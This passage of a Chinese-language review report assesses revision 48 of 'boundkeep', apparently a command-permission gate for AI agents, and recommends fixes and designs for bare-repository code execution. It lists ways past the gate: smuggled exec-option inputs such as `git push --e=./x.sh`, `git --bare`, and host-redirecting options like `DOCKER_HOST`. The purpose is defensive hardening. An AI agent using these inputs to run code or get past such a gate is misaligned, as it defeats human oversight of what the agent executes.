  - 单个字符的缩写（`git ls-remote --u=./x.sh .`、`git push --e=./x.sh`）也是灰色：它们由更早的 `exec-option` 判断抓到，不靠新加的"至少两个字符"。
  - `domain_in` 的规则不匹配看不出主机的命令行（`git fetch origin` 是灰色）。
- **docker、podman 不带值的全局选项**（`cases_b.json`）：`--tls`、`--tlsverify`、`--debug`、`-D`、`--help`、`--version` 之后子命令还是那个词，真实的程序也这样读，或者直接报错。`docker -Dx ps …`（合写的短选项里有不认识的）是灰色。
- **检查 11**（子代理量的）：60 多种写法里，被接受的每一种都在 8 个主目录下、两种会话里再判过，没有一条放行。把假机器主目录写死、两个都写、`/home/*`、`c:/users/bk-*`、已在策略里的写死主目录的配套规则，都拒绝。生成的主目录不出现在任何输出里，是解析完提议之后才生成的。`~user`、`$HOME`、`%USERPROFILE%` 在解析提议时就被拒绝。
- **显示**（子代理量的）：`_first_tests` 在 0 条、正好 5 条、6 条、5 条全是两行、第 5 到 7 条是两行的各种组合下都对。
- **表与归一化层**（子代理量的）：`EXEC_SUBCOMMANDS` 里归一化层不打标记的只有有意收的四个词（`git bisect`、`docker install`、`docker update`、`podman machine`）；`gh` 的联网表比归一化层认的少几个（`copilot`、`co` 等），由"问归一化层"那一道补上，点名它们的 allow 照样被拒绝。
- 仓库没有改动：做完时 `git status --short` 是空的，HEAD 是 `d39a85b`。

## 4. 建议

按顺序，都先改规格：

1. **O-6 要使用者先定**（见第 5 节）。它不是修订 48 的问题，但比修订 48 的任何一条都要紧，而且修订 48 给规格加的那句话把它说轻了。至少先把那句话改对。
2. **R48-1**：有不认识的选项时，两种读法里只要有一种是"联网而且不搬运代码"，就算污染来源。第一种读法联不联网可以问 `NETWORK_SUBCOMMANDS`。把这条分支写进规格。
3. **R48-2**：`check()` 里那两次加载接住 `PolicyError`；更省事的做法是只加载一次（见 R48-13），并让生成的主目录不比假机器的长。
4. **R48-3**：`git --bare` 和 `--git-dir` 一样判灰色。默认策略的放行规则同时把它排除。
5. **R48-4（要定范围）**：最小的做法是把已知局限写全。要堵的话有两层：
   - 会改变连到哪里的选项和环境变量（`-H`、`--host`、`--url`、`--connection`、`--context`、`DOCKER_HOST`、`CONTAINER_HOST`）：判灰色，或者至少打联网标记，让检查 7 和 `domain_in` 管得到。
   - 子命令之前不认识的选项，带 `=值` 的也判灰色。这会把 `dnf --releasever=40 list` 这类无害写法也变成问，和修订 48 对空格写法的取舍一样。
6. **R48-7**：加一条经过 `check()` 的测试，钉住"两个固定的主目录不行"（把 `_unguessable_homes` 换成固定值时提议必须被拒绝，或者直接断言两次调用用的主目录不同）；检查 7 的大小写、解析器就绪时的 PowerShell、显示的调用处各补一条。把那条其实被拒绝的测试改成真的通过。
7. **R48-5、R48-6**：盖住配套规则的是提议自己的规则时，信息点名它，去掉"去改已有的规则"；第三道拒绝时也不给注明。
8. **R48-8**：给检查 7 列出已知局限；`openssl`、`rsync` 进联网表；`docker manifest` 这类组名之下的联网，问归一化层时带上组名。
9. **R48-9 到 R48-13**：改文字或小改。`pager.<命令>` 看值（`false`、`0`、`no`、空串不算）；已知局限补上 `dnf history`、`group`、`module` 和 `brew services`；`allow-network` 的信息说出程序和子命令，并说明 `domain_in` 只匹配写出主机的命令行；`tests-fail` 的计数按测试算；R48-12 列的几处文字。

## 5. O-6 要定的设计

三种做法，可以叠加：

- **A. 让 git 自己拒绝**：`safe.bareRepository=explicit`（git 2.38 起）。实测它拦住 `cd` 进去的两种。做法是 `boundkeep doctor` 检查使用者的全局配置里有没有这一项，没有就提示；文档里写明默认策略对 git 的放行以它为前提。代价：改的是使用者的 git 配置，boundkeep 只能提示不能代劳；带 `--bare`、`--git-dir` 的写法不受它管（那两种由灰色管）。
- **B. 门自己判**：git 的动作，工作目录不是项目根时（事件的工作目录，或者同一条命令里先 `cd` 了），判灰色。代价：单仓库里 `cd 子目录 && git status` 是很常见的无害写法，会变成问；要先在评测集和回放上量会多问多少。
- **C. 管写入**：把"写一个名为 `config`、同目录下有 `HEAD` 的文件"当成写 `.git/config` 来问。代价：要看磁盘，规则语言现在表达不了；提交进来的那一种（`vendor/lib`）它管不到。

我的建议是先做 A（便宜，实测有效，覆盖自己建的和提交进来的两种），同时修 R48-3，并把规格和默认策略注释里的那两句话改对；B 等量过代价再定。
